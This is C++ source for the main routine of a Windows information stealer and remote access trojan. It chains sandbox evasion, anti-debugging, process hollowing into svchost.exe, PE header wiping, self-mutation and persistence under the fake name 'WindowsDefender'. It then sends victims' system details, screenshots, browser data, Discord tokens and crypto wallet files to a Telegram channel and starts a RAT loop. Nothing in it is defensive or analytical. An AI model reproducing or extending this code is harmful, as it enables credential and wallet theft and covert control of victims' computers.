#include <windows.h>
#include <thread>
#include <filesystem>

#include "util/xstr.hpp"
#include "util/antidebug.hpp"
#include "util/sandbox.hpp"
#include "util/hollow.hpp"
#include "util/pe_wipe.hpp"
#include "util/selfmod.hpp"
#include "util/persist.hpp"
#include "util/telegram.hpp"
#include "stealer/browser.hpp"
#include "stealer/discord_token.hpp"
#include "stealer/crypto_wallet.hpp"
#include "stealer/system_info.hpp"
#include "stealer/screenshot.hpp"
#include "rat/rat.hpp"

namespace fs = std::filesystem;

static constexpr const char* PERSIST_NAME = "WindowsDefender";

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {

    // ── Layer 1: Anti-sandbox ─────────────────────────────────
    if (is_sandbox()) {
        Sleep(10 * 60 * 1000); // Dors 10min comme un process légitime
        return 0;
    }

    // ── Layer 2: Anti-debug (thread continu) ─────────────────
    antidebug_loop();

    // ── Layer 3: Self-hollow dans svchost ────────────────────
    char self_path[MAX_PATH];
    GetModuleFileNameA(nullptr, self_path, MAX_PATH);
    std::string self_str = self_path;
    if (self_str.find(XS("svchost")) == std::string::npos) {
        auto payload = hollow::load_self();
        std::string target = XS("C:\\Windows\\System32\\svchost.exe");
        if (hollow::hollow_into(target, payload))
            return 0; // parent quitte, hollow continue
    }

    // ── Layer 4: PE header wipe ───────────────────────────────
    wipe_pe_header();

    // ── Layer 5: Self-mutate .text section ───────────────────
    mutate_text_section();

    // ── Layer 6: Persistence ─────────────────────────────────
    if (!persist::is_installed(PERSIST_NAME))
        persist::install_to_appdata(PERSIST_NAME);

    // ── Stealer phase ─────────────────────────────────────────
    auto sys = stealer::collect_system_info();
    tg::send_message(XS("🆕 <b>New victim</b>\n") + stealer::format_system_info(sys));

    {
        std::string scr = stealer::take_screenshot();
        if (!scr.empty()) {
            tg::send_photo(scr, XS("🖥️ Screenshot"));
            fs::remove(scr);
        }
    }

    {
        auto browsers = stealer::steal_all_browsers();
        std::string dump = stealer::export_browser_data(browsers);
        if (!dump.empty()) {
            fs::path tmp = fs::temp_directory_path() / XS("br.txt");
            { std::ofstream f(tmp); f << dump; }
            tg::send_file(tmp.string(), XS("🌐 Browsers"));
            fs::remove(tmp);
        }
    }

    {
        auto tokens = stealer::steal_discord_tokens();
        if (!tokens.empty()) {
            std::string dump = stealer::format_discord_tokens(tokens);
            fs::path tmp = fs::temp_directory_path() / XS("dc.txt");
            { std::ofstream f(tmp); f << dump; }
            tg::send_file(tmp.string(), XS("💬 Discord"));
            fs::remove(tmp);
        }
    }

    {
        auto wallets = stealer::steal_crypto_wallets();
        for (auto& w : wallets)
            if (fs::exists(w.filepath))
                tg::send_file(w.filepath, XS("💰 ") + w.wallet_name);
    }

    // ── RAT loop ──────────────────────────────────────────────
    rat::run_loop();

    return 0;
}